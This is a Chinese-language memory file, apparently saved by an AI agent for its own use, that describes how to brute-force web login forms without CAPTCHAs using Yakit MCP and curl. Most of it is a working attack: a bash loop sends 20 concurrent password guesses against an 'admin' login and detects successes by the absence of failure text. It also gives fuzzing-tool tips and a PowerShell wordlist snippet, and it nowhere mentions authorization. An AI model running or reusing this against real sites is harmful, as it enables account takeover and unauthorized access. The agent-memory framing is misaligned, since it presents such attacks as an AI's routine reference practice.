---
name: web-brute-force
description: 无验证码 Web 登录爆破通用方案（Yakit MCP + curl 并发）
metadata: 
  node_type: memory
  type: reference
  originSessionId: <SESSION_ID>
---

# Web 表单爆破 — 无验证码场景

## Yakit 角色定位

**Yakit MCP = 转发器。** 我出 POC/payload，Yakit 负责发到目标。
- `http_fuzzer`：提供完整请求 + payload，Yakit 转发
- `create_web_fuzzer_tab`：开 UI 标签页辅助调试
- 不依赖 Yakit fuzztag 字典展开（MCP 层 `{{pass()}}` 不工作），字典逻辑在 CLI 搞定

## 核心结论

**Yakit `http_fuzzer` 的 `{{pass()}}` / `{{file()}}` 在 MCP API 层不展开字典**（`render_fuzztag` 验证过），但 Yakit **桌面端 UI** 的 Web Fuzzer 完整支持 fuzztag。

## 全自动爆破方案

### 方案 A：curl 并发循环（推荐，全 CLI）

```bash
URL="https://target.com/login"
cat passwords.txt | while IFS= read -r pass; do
  [ -z "$pass" ] && continue
  (
    resp=$(curl -s -k -X POST "$URL" \
      -d "username=admin&password=$pass&submit=Login")
    # 成功时不含失败特征，失败时含"用户名不存在"/"密码错误"
    echo "$resp" | grep -q "失败特征字符串" || echo "✅ HIT: admin/$pass"
  ) &
  # 控制并发数（设20）
  while [ "$(jobs -r | wc -l)" -ge 20 ]; do sleep 0.05; done
done
wait
```

### 方案 B：Yakit `create_web_fuzzer_tab`（开 UI 标签页）

Yakit UI 中完整支持 `{{pass()}}` / `{{user()}}` / `{{file()}}` 等所有 fuzztag，但需手动点发送。

### 方案 C：Yakit `http_fuzzer`（MCP，有限支持）

`{{int(1-100)}}` 这种生成器类 fuzztag 可以工作，字典类不行。

## 关键技巧

1. **字典放 Windows 路径**：Yakit fuzztag 不认 `/tmp/`，必须 `C:\Users\<用户>\Desktop\pass.txt`
2. **失败特征比成功特征可靠**：用 `grep -v "失败特征"` 而不是 `grep "成功特征"`，避免页面模板里的关键词误报（如 `token` 出现在每个页面中）
3. **并发数 20**：Windows 环境下实测 20 并发稳定
4. **Content-Type 自动区分**：表单用 `application/x-www-form-urlencoded`，API 用 `application/json`

## 生成字典（PS）

```powershell
@'
pass1
pass2
'@ | Set-Content C:\Users\<用户>\Desktop\passwords.txt -Encoding utf8
```
